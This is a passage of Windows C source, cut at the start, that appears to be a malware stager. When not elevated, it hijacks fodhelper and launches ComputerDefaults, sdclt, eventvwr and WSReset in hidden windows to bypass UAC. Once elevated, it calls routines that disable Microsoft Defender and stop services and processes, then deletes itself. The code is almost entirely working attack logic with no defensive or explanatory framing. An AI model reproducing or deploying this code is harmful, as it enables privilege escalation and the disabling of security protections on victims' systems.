            if (Process32FirstW(s, &e)) do { if (!lstrcmpiW(e.szExeFile, L"explorer.exe")) { found = TRUE; break; } } while (Process32NextW(s, &e));
            CloseHandle(s);
            if (found) return;
        }
    }
}
int WINAPI WinMain(HINSTANCE hI, HINSTANCE hP, LPSTR cl, int cs) {
    _init_paths();
    g_keep = (cl && StrStrA(cl, "-keep"));
    BOOL noExp = (cl && StrStrA(cl, "-noexplorer"));
    BOOL direct = _is_elevated() && !(cl && StrStrA(cl, "-elev"));
    if (!direct) {
        DeleteFileW(g_done);
        WCHAR slf[1024]; GetModuleFileNameW(0, slf, 1024);
        _fodhelper_stage(slf);
        ShellExecuteW(0, L"open", L"ms-settings:appsfeatures", 0, 0, SW_SHOWNORMAL);
        STARTUPINFOW si; PROCESS_INFORMATION pi; WCHAR c[128];
        ZeroMemory(&si, sizeof(si)); si.cb = sizeof(si);
        lstrcpyW(c, L"cmd.exe /c ComputerDefaults");
        if (CreateProcessW(0, c, 0,0,0, CREATE_NO_WINDOW, 0,0, &si, &pi)) { CloseHandle(pi.hThread); CloseHandle(pi.hProcess); }
        ZeroMemory(&si, sizeof(si)); si.cb = sizeof(si);
        lstrcpyW(c, L"sdclt.exe /kickoffelev");
        if (CreateProcessW(0, c, 0,0,0, CREATE_NO_WINDOW, 0,0, &si, &pi)) { CloseHandle(pi.hThread); CloseHandle(pi.hProcess); }
        ZeroMemory(&si, sizeof(si)); si.cb = sizeof(si);
        lstrcpyW(c, L"eventvwr.exe");
        if (CreateProcessW(0, c, 0,0,0, CREATE_NO_WINDOW, 0,0, &si, &pi)) { CloseHandle(pi.hThread); CloseHandle(pi.hProcess); }
        ZeroMemory(&si, sizeof(si)); si.cb = sizeof(si);
        lstrcpyW(c, L"WSReset.exe");
        if (CreateProcessW(0, c, 0,0,0, CREATE_NO_WINDOW, 0,0, &si, &pi)) { CloseHandle(pi.hThread); CloseHandle(pi.hProcess); }
        for (int i = 0; i < 90; i++) { Sleep(500); if (GetFileAttributesW(g_done) != INVALID_FILE_ATTRIBUTES) break; }
        if (!noExp) _shell_back();
        _fodhelper_clean();
        if (!g_keep) _wipe();
        return 0;
    }
    HANDLE mu = CreateMutexW(0, FALSE, L"kobs_k");
    if (GetLastError() == ERROR_ALREADY_EXISTS) { if (mu) CloseHandle(mu); return 0; }
    _defender_off();
    _stop_services();
    _stop_processes();
    HANDLE dn = CreateFileW(g_done, GENERIC_WRITE, 0, 0, CREATE_ALWAYS, 0, 0);
    if (dn != INVALID_HANDLE_VALUE) CloseHandle(dn);
    if (mu) CloseHandle(mu);
    if (direct) {
        if (!noExp) _shell_back();
        _fodhelper_clean();
        if (!g_keep) _wipe();
    }
    return 0;
}